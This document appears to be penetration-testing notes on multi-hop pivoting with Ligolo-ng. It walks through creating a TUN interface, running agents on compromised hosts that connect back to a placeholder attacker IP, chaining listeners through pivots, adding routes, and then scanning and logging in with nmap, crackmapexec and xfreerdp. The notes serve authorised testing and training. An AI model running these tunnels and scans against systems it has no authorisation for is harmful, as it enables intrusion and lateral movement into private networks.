# Ligolo-ng — Multi-Hop Operator Notes

## 1. Server & Agent Binary Acquisition

* Download the correct **Ligolo-ng proxy** binary for the attack machine.
* Download the appropriate **agent** binary for each compromised host's OS/architecture.
* Transfer the agent to the compromised host.

---

## 2. Proxy Initialization — Attack Machine

### Create TUN interface

```bash
sudo ip tuntap add user $USER mode tun ligolo
sudo ip link set ligolo up
```

### Start Ligolo proxy

Self-signed certificate:

```bash
./proxy -selfcert
```

Trusted certificate:

```bash
./proxy -certfile <cert.pem> -keyfile <key.pem>
```

Leave the proxy running.

---

## 3. First Pivot — Agent Connection (Compromised target1)

### Linux

```bash
chmod +x ./agent
./agent -connect <ATTACKER_IP>:11601 -ignore-cert
```

### Windows

```powershell
.\agent.exe -connect <ATTACKER_IP>:11601 -ignore-cert
```

Use `-ignore-cert` only when connecting to a self-signed proxy.

---

## 4. Establish First Tunnel

From the Ligolo console:

```text
session
```

Select the connected agent.

```text
start
```

View the agent's interfaces:

```text
ifconfig
```

Identify the internal network reachable through the pivot.

### Add route — Attack machine (a new terminal, not inside the ligolo server)

```bash
sudo ip route add <TARGET_NETWORK_CIDR> dev ligolo
```

### Verify

```bash
ip route
ping -c 2 <INTERNAL_TARGET>
```

You can now interact with hosts on that routed network using normal Layer-3 networking.

---

# 5. Multi-Pivot / Double Pivot

Topology:

```text
Attackbox
    |
    v
PH1
    |
    v
PH2
    |
    v
Target Network
```

The important concept:

> **Each additional pivot requires the next agent to connect through the previous pivot.**

---

## 5.1 Create Listener on PH1

From the Ligolo console, select the **PH1 session** and create a listener:

```text
listener_add --addr 0.0.0.0:11601 --to 127.0.0.1:11601 --tcp
```

This forwards connections arriving at PH1's port `11601` to the Ligolo proxy connection.

---

## 5.2 Transfer Agent to PH2 (Compromised target 2)

Transfer the appropriate agent through the first tunnel.

Example:

```bash
scp ./agent <USER>@<PH2_IP>:/tmp/agent
```

Windows example:

```bash
scp ./agent.exe <USER>@<PH2_IP>:/path/to/agent.exe
```

---

## 5.3 PH2 Agent Connection

**Do NOT connect PH2 directly to the Attack machine.**

Connect it to the **internal address of PH1**:

```bash
./agent -connect <PH1_INTERNAL_IP>:11601 -ignore-cert
```

Windows:

```powershell
.\agent.exe -connect <PH1_INTERNAL_IP>:11601 -ignore-cert
```

---

## 5.4 Start PH2 Tunnel

Return to the Ligolo session menu:

```text
session
```

Select the PH2 agent.

```text
start
```

Check the interfaces:

```text
ifconfig
```

Identify the network behind PH2.

---

## 5.5 Route PH2 Network

On the Attack machine:

```bash
sudo ip route add <PH2_NETWORK_CIDR> dev ligolo
```

Verify:

```bash
ip route
ping -c 2 <PH2_TARGET>
```

You now have:

```text
Attackbox
   |
   | Ligolo
   v
 PH1
   |
   | Listener
   v
 PH2
   |
   | Route
   v
Target
```

---

# 6. Additional Pivot — Repeat

For a third/further pivot:

```text
PH1 → PH2 → PH3 → Target
```

Repeat the same pattern:

```text
1. Create listener on previous pivot
2. Transfer agent to next pivot
3. Start agent on next pivot
4. Connect it to previous pivot's internal IP
5. Select new Ligolo session
6. start
7. Identify newly reachable network
8. Add route
9. Verify connectivity
```

### Generic pattern

```text
Previous Pivot
      |
      | listener :11601
      v
Next Pivot
      |
      | agent
      v
Next Internal Network
```

---

# 7. Verification & Usage

Once the required routes exist, use normal network tools.

### Routing

```bash
ip route
```

### Connectivity

```bash
ping -c 2 <TARGET>
```

### Nmap

```bash
nmap -sT -Pn -p- <TARGET>
```

### SMB

```bash
crackmapexec smb <TARGET> -u <USER> -p '<PASSWORD>'
```

### RDP

```bash
xfreerdp /v:<TARGET> /u:<USER> /p:'<PASSWORD>' /cert:ignore
```

**Proxychains is generally unnecessary for traffic that can use the Layer-3 route through Ligolo.**

---

# 8. Quick Mental Model

```text
TUN
 ↓
Proxy
 ↓
Agent
 ↓
Session
 ↓
start
 ↓
Route
 ↓
Verify
 ↓
Listener
 ↓
Next Agent
 ↓
Next Session
 ↓
start
 ↓
Next Route
 ↓
Target
```

### The rule to remember

**One pivot = one reachable network + one route.**

**Another pivot = listener → next agent → next session → next route.**
